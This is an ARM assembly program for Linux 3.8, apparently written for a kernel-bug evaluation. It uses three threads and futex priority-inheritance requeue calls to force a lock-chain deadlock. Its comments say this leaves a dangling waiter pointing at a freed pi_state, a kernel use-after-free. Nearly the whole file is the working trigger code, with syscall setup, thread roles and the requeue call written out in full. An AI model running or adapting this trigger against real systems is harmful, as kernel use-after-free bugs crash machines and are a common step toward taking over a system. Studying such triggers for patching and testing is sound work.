.arm
.syntax unified
.global _start
@ g1: CANONICAL 3-TASK GhostLock trigger for Linux 3.8.
@   W (clone1): LOCK_PI(chain) -> owns chain; then WAIT_REQUEUE_PI(wait, uaddr2=target)
@   O (clone2): LOCK_PI(target) -> owns target; then LOCK_PI(chain) -> BLOCKS (W owns chain)
@   M (this eval thread): CMP_REQUEUE_PI(wait, nr_wake=1, nr_requeue=1, uaddr2=target)
@   Cycle W->O->W makes rt_mutex_adjust_prio_chain return -EDEADLK in M's context;
@   remove_waiter clears M->pi_blocked_on (not W's) and futex_requeue frees the pi_state,
@   leaving W->pi_blocked_on dangling at its on-stack rt_waiter whose ->lock is the freed
@   pi_state (UAF). Then all three park forever (nothing returns - F141 rule).
@ data(r11): 00 f_wait 04 f_target 08 f_chain 0c mbase 10 pidW 14 pidO
@   1c W lockchain ret 20 W waitret 24 O locktarget ret 28 M requeue ret 2c O lockchain ret
@   40 W_owns_chain 44 O_chain_attempt 48 O_target_ready 4c W_waiting 50 M_go
@   60 timespec 110 W hb 120 O hb 130 M hb
_start:
    push {r4-r11, lr}
    @ ---- mmap data 0x4000 ----
    mov r0, #0
    movw r1, #0x4000
    mov r2, #3
    mov r3, #0x22
    mvn r4, #0
    mov r5, #0
    stmdb sp!, {r4, r5}
    mov r7, #192
    svc #0
    add sp, sp, #8
    mov r11, r0
    @ zero data word-by-word
    mov r2, #0
    mov r3, #0
1:  str r3, [r11, r2]
    add r2, r2, #4
    cmp r2, #0x400
    bne 1b
    str r11, [r11, #0x0c]
    @ ---- mmap stacks 0x40000 ----
    mov r0, #0
    movw r1, #0x0000
    movt r1, #0x0004
    mov r2, #3
    mov r3, #0x22
    mvn r4, #0
    mov r5, #0
    stmdb sp!, {r4, r5}
    mov r7, #192
    svc #0
    add sp, sp, #8
    mov r10, r0
    str r10, [r11, #0x34]

    @ ---- clone1 = W (stack top r10+0x10000) ----
    movw r0, #0x0f00
    movt r0, #0x003d
    movw r1, #0x0000
    movt r1, #0x0001
    add r1, r1, r10
    mov r2, #0
    mov r3, #0
    mov r4, #0
    mov r7, #120
    svc #0
    cmp r0, #0
    beq child_dispatch
    str r0, [r11, #0x10]

    @ ---- clone2 = O (stack top r10+0x30000) ----
    movw r0, #0x0f00
    movt r0, #0x003d
    movw r1, #0x0000
    movt r1, #0x0003
    add r1, r1, r10
    mov r2, #0
    mov r3, #0
    mov r4, #0
    mov r7, #120
    svc #0
    cmp r0, #0
    beq child_dispatch
    str r0, [r11, #0x14]
    b parent_main

child_dispatch:
    @ sp == child_stack. W: r10+0x10000 (< r10+0x20000). O: r10+0x30000 (>).
    mov r2, sp
    movw r3, #0x0000
    movt r3, #0x0002
    add r3, r3, r10
    cmp r2, r3
    bhi role_O
    b role_W

@ ================= W =================
role_W:
    add r0, r11, #0x08
    mov r1, #6
    mov r2, #0
    mov r3, #0
    mov r4, #0
    mov r5, #0
    mov r7, #240
    svc #0
    str r0, [r11, #0x1c]
    mov r2, #1
    str r2, [r11, #0x40]
w_wait_o:
    ldr r3, [r11, #0x44]
    cmp r3, #1
    bne w_wait_o
    mov r2, #1
    str r2, [r11, #0x4c]
    add r0, r11, #0x00
    mov r1, #11
    mov r2, #0
    mov r3, #0
    add r4, r11, #0x04
    mov r5, #0
    mov r7, #240
    svc #0
    str r0, [r11, #0x20]
w_park:
    mov r4, #0
w_loop:
    add r0, r11, #0x110
    mov r1, #0
    mov r7, #162
    svc #0
    add r4, r4, #1
    str r4, [r11, #0x114]
    b w_loop

@ ================= O =================
role_O:
    add r0, r11, #0x04
    mov r1, #6
    mov r2, #0
    mov r3, #0
    mov r4, #0
    mov r5, #0
    mov r7, #240
    svc #0
    str r0, [r11, #0x24]
    mov r2, #1
    str r2, [r11, #0x48]
o_wait_w:
    ldr r3, [r11, #0x40]
    cmp r3, #1
    bne o_wait_w
    mov r2, #1
    str r2, [r11, #0x44]
    @ LOCK_PI(chain) -> blocks because W owns chain
    add r0, r11, #0x08
    mov r1, #6
    mov r2, #0
    mov r3, #0
    mov r4, #0
    mov r5, #0
    mov r7, #240
    svc #0
    str r0, [r11, #0x2c]
o_park:
    mov r5, #0
o_loop:
    add r0, r11, #0x120
    mov r1, #0
    mov r7, #162
    svc #0
    add r5, r5, #1
    str r5, [r11, #0x124]
    b o_loop

@ ================= M (requeuer) =================
parent_main:
p_wait:
    ldr r3, [r11, #0x40]
    cmp r3, #1
    bne p_wait
    ldr r3, [r11, #0x48]
    cmp r3, #1
    bne p_wait
    ldr r3, [r11, #0x44]
    cmp r3, #1
    bne p_wait
    @ let O actually block on chain and W actually queue: nanosleep 300ms
    mov r2, #0
    str r2, [r11, #0x60]
    movw r2, #0xE100
    movt r2, #0x11E1
    str r2, [r11, #0x64]
    add r0, r11, #0x60
    mov r1, #0
    mov r7, #162
    svc #0
    @ CMP_REQUEUE_PI(wait, nr_wake=1, nr_requeue=1, uaddr2=target, val3=0)
    add r0, r11, #0x00
    mov r1, #12
    mov r2, #1
    mov r3, #1
    add r4, r11, #0x04
    mov r5, #0
    mov r7, #240
    svc #0
    str r0, [r11, #0x28]
p_park:
    mov r6, #0
p_loop:
    add r0, r11, #0x130
    mov r1, #0
    mov r7, #162
    svc #0
    add r6, r6, #1
    str r6, [r11, #0x134]
    b p_loop
